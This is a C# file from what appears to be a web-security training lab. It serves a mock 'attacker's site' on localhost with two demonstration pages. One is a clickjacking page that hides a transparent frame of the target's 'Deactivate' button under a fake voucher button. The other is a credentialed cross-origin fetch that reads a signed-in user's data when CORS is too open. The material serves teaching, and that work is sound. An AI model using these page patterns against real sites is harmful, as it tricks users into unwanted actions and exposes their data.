namespace Rampart.Web.Chapters.Ch04.Attacker;

// The "attacker's site" for the chapter 4 hands-on trials. Rampart itself serves it, but on
// another address, https://localhost:5002: to the browser it is another origin (the port changes),
// so the frame rules (4.1) and the CORS rules (4.2) behave as with an outside site.
// The two pages exist only on that port: they cannot be found from https://localhost:5001.
public static class AttackerSite
{
    public const string Host = "localhost:5002";

    // The Rampart address, the targeted site.
    private const string Rampart = "https://localhost:5001";

    public static void Map(IEndpointRouteBuilder app)
    {
        var site = app.MapGroup("").RequireHost(Host).AllowAnonymous();
        site.MapGet("/", () => Results.Content(Index, "text/html"));
        site.MapGet("/coupon", () => Results.Content(Voucher, "text/html"));
        site.MapGet("/bank", () => Results.Content(Account, "text/html"));
    }

    private static string Page(string title, string body) =>
        $$"""
        <!doctype html><html lang="en"><head><meta charset="utf-8">
        <title>{{title}}</title>
        <style>
          body { font-family: system-ui, sans-serif; margin: 0; background: #f6f3ee; color: #2b2b2b; }
          .wrap { max-width: 760px; margin: 0 auto; padding: 32px; }
          .flag { background: #7a1f1f; color: #fff; padding: 8px 16px; font-size: 14px; }
          .card { background: #fff; border: 1px solid #e0d8cc; border-radius: 12px; padding: 28px; }
          button { font-size: 16px; padding: 12px 22px; border: 0; border-radius: 8px;
                   background: #0d6efd; color: #fff; cursor: pointer; }
        </style></head><body>
        <div class="flag">Rampart Lab page — it pretends to be an outside site (port 5002).</div>
        <div class="wrap">{{body}}</div></body></html>
        """;

    private static readonly string Index = Page("Attacker's site",
        """
        <div class="card">
          <h1>Attacker's site</h1>
          <p>Two sample pages used in the chapter 4 trials:</p>
          <ul>
            <li><a href="/coupon">/coupon</a> — case 4.1, the frameable page (clickjacking).</li>
            <li><a href="/bank">/bank</a> — case 4.2, CORS too open.</li>
          </ul>
        </div>
        """);

    // Case 4.1. The bait: a visible "Claim" button. Over it, transparent, the Rampart "Users" page
    // sits in a frame, shifted so that its "Deactivate" button falls exactly under "Claim".
    // The "Show the hidden frame" box makes it visible, so you can see the trick.
    private static readonly string Voucher = Page("You won a voucher",
        $$"""
        <div class="card" style="position:relative">
          <div style="position:relative;z-index:100;background:#fff">
            <h1>You won a $50 voucher</h1>
            <p>Press the button to claim it.</p>
            <label style="display:block;margin-bottom:16px;font-size:14px">
              <input type="checkbox" id="reveal"> Show the hidden frame
            </label>
          </div>
          <div style="position:relative;width:320px;height:60px">
            <button style="position:absolute;top:0;left:0;z-index:1">Claim your voucher</button>
            <iframe id="frame" src="{{Rampart}}/users"
                    style="position:absolute;top:-318px;left:-700px;width:900px;height:760px;
                           border:0;opacity:0.001;z-index:2"></iframe>
          </div>
        </div>
        <script>
          document.getElementById('reveal').addEventListener('change', e => {
            document.getElementById('frame').style.opacity = e.target.checked ? '0.6' : '0.001';
          });
        </script>
        """);

    // Case 4.2. The page tries to read the Rampart portal summary from the signed-in user's
    // browser: a call "from another site", with cookies (credentials: include).
    // If the server grants CORS permission, the data text appears here; otherwise the browser
    // blocks the read and the error is written.
    private static readonly string Account = Page("Exclusive offer",
        $$"""
        <div class="card">
          <h1>Exclusive offer</h1>
          <p>We are loading your account from the business app…</p>
          <pre id="out" style="white-space:pre-wrap;background:#f0ece4;padding:16px;border-radius:8px">please wait…</pre>
        </div>
        <script>
          fetch('{{Rampart}}/portal/api/status', { credentials: 'include' })
            .then(r => r.json())
            .then(d => { document.getElementById('out').textContent =
              "Data read by the attacker's site:\n" + JSON.stringify(d, null, 2); })
            .catch(e => { document.getElementById('out').textContent =
              'The browser blocked the read (CORS): ' + e; });
        </script>
        """);
}
